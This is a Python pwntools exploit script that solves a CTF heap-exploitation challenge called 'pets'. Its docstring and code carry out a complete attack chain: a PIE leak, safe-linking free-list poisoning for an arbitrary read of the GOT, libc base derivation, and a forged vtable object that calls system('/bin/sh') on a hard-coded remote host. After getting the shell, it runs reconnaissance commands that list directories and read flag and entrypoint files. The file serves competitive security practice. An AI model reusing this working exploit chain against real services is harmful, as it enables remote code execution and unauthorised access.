#!/usr/bin/env python3
"""
CTF Pawn PWN #004 - "pets"

C++ virtual-dispatch heap challenge.  The Animal vtable (0x4c60) is in the
vtable whitelist and its speak() implementation performs:

    fn = *(u64 *)(this + 8) ^ 0x5f3759df2f2f2f2f;
    fn(this + 0x10);

so a whitelisted Animal object gives an arbitrary call with a controlled
argument.  We leak PIE via menu option 9 (prints the pet's vptr), build an
arbitrary read via the custom safe-linked allocator free list (poison a
class-0 free chunk so the next allocation returns &notes[1], then make
notes[1] point at the GOT), leak printf/write, and derive libc base.
Finally we poke a live pet into an Animal object whose name encodes
system() and whose argument is "/bin/sh".

Remote libc: Debian glibc 2.43 (libc6_2.43-5/6_amd64)
    printf = 0x5adc0
    write  = 0x106ee0
    system = 0x541b0
"""
import re
import sys
import time

from pwn import *

context.log_level = 'info'

HOST = '169.58.126.107'
PORT = 5007
MASK = (1 << 64) - 1
CONST = 0x5f3759df2f2f2f2f

# remote Debian glibc 2.43 offsets
OFF_PRINTF = 0x5adc0
OFF_WRITE = 0x106ee0
OFF_SYSTEM = 0x541b0

ANIMAL_VTABLE = 0x4c60
CAT_VTABLE = 0x4cb0
GOT_PRINTF = 0x4f68
NOTES1 = 0x5128


def rol(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK


def ror(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK


FLAG_RE = re.compile(rb'[A-Za-z0-9_]*\{[^}\r\n]{4,200}\}')


class Session:
    def __init__(self):
        self.io = remote(HOST, PORT)
        self.io.recvuntil(b'> ')

    def add_pet(self, idx, kind, name):
        io = self.io
        io.sendline(b'1')
        io.recvuntil(b'Index (0-15): ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Kind (0=cat, 1=dog): ')
        io.sendline(str(kind).encode())
        io.recvuntil(b'Name: ')
        io.sendline(name)
        io.recvuntil(b'> ')

    def remove_pet(self, idx):
        io = self.io
        io.sendline(b'2')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'> ')

    def leak_qword(self, idx):
        io = self.io
        io.sendline(b'9')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        line = io.recvline()
        io.recvuntil(b'> ')
        return int(line.strip(), 16)

    def poke(self, idx, payload):
        assert len(payload) == 0x20
        io = self.io
        io.sendline(b'3')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Bytes (up to 32): ')
        io.send(payload)
        io.recvuntil(b'> ')

    def add_note(self, idx, size, content):
        io = self.io
        io.sendline(b'5')
        io.recvuntil(b'Index (0-15): ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Size: ')
        io.sendline(str(size).encode())
        io.recvuntil(b'Content: ')
        io.send(content)
        io.recvuntil(b'> ')

    def peek_note(self, idx, nbytes=0x20):
        io = self.io
        io.sendline(b'7')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Note: ')
        data = io.recvn(nbytes)
        io.recvline()
        io.recvuntil(b'> ')
        return data


def try_once():
    s = Session()
    io = s.io

    # ---- PIE leak ----
    s.add_pet(0, 0, b'AAAA')   # attack/scratch pet
    s.add_pet(1, 0, b'BBBB')   # live pet for the final call
    base = s.leak_qword(1) - CAT_VTABLE
    if base & 0xfff:
        raise ValueError('bad PIE leak')
    log.info('PIE base: %#x', base)

    # ---- arbitrary read setup ----
    s.remove_pet(0)                       # free list[0] = pet0, *pet0 = rol(pet0,7)
    leak = s.leak_qword(0)
    pet0 = ror(leak, 7)
    if rol(pet0, 7) != leak:
        raise ValueError('bad heap leak')

    T = base + NOTES1                     # &notes[1]
    s.poke(0, p64(T ^ rol(pet0, 7)) + b'\x00' * 24)
    s.add_note(0, 0x20, b'A')             # pops pet0, free list[0] = T
    s.add_note(1, 0x20, p64(base + GOT_PRINTF) + b'\x00' * 24)
    got = s.peek_note(1, 0x20)
    printf_addr = u64(got[0:8])
    write_addr = u64(got[8:16])
    log.info('GOT: printf=%#x write=%#x', printf_addr, write_addr)

    if printf_addr >> 40 != 0x7f or write_addr >> 40 != 0x7f:
        raise ValueError('GOT leak failed')

    libc_base = printf_addr - OFF_PRINTF
    if libc_base & 0xfff:
        raise ValueError('libc base not page aligned')
    if write_addr - OFF_WRITE != libc_base:
        raise ValueError('printf/write base mismatch')
    system = libc_base + OFF_SYSTEM
    log.success('libc base: %#x  system: %#x', libc_base, system)

    # ---- final arbitrary call: system("/bin/sh") ----
    payload = p64(base + ANIMAL_VTABLE) + p64(system ^ CONST) + b'/bin/sh\x00'.ljust(16, b'\x00')
    s.poke(1, payload)

    io.sendline(b'4')
    io.recvuntil(b'Index: ')
    io.sendline(b'1')
    time.sleep(0.5)

    # ---- interact ----
    io.sendline(b'echo SHELL_OK_$((40+2)); id; pwd; ls -la /; '
                b'echo ---FLAGDIR---; ls -la /flag; echo ---FLAGFILE---; cat /flag/flag.txt; echo ---ENDFLAG---; '
                b'ls -la /challenge; cat /entrypoint.sh 2>/dev/null; '
                b'cat /flag 2>/dev/null; cat /flag.txt 2>/dev/null; '
                b'cat /home/*/flag 2>/dev/null; cat /home/*/flag.txt 2>/dev/null; '
                b'cat flag 2>/dev/null; cat flag.txt 2>/dev/null; '
                b'find / -maxdepth 3 -iname "*flag*" 2>/dev/null | head -20')
    time.sleep(1.5)
    out = io.recvrepeat(3)
    log.info('shell output:\n%s', out.decode('latin-1', errors='replace'))

    if b'SHELL_OK_42' not in out:
        raise ValueError('no shell')

    # If a flag-looking file was found but not printed, fetch it.
    paths = re.findall(rb'(/[^\s]*flag[^\s]*)', out)
    for p in paths[:10]:
        io.sendline(b'cat ' + p)
    if paths:
        time.sleep(1.0)
        out += io.recvrepeat(2)

    m = FLAG_RE.search(out)
    if not m:
        io.sendline(b'cat /flag* /home/*/flag* /root/flag* 2>/dev/null')
        time.sleep(1.0)
        out += io.recvrepeat(2)
        m = FLAG_RE.search(out)

    return (m.group(0).decode() if m else None), out


def main():
    last = b''
    for attempt in range(1, 6):
        log.info('attempt %d', attempt)
        try:
            flag, out = try_once()
        except Exception as e:
            log.warning('attempt failed: %s', e)
            continue
        if flag:
            print('[+] FLAG: %s' % flag)
            return 0
        last = out
    log.failure('no flag found; last output:\n%s', last.decode('latin-1', errors='replace'))
    return 1


if __name__ == '__main__':
    sys.exit(main())
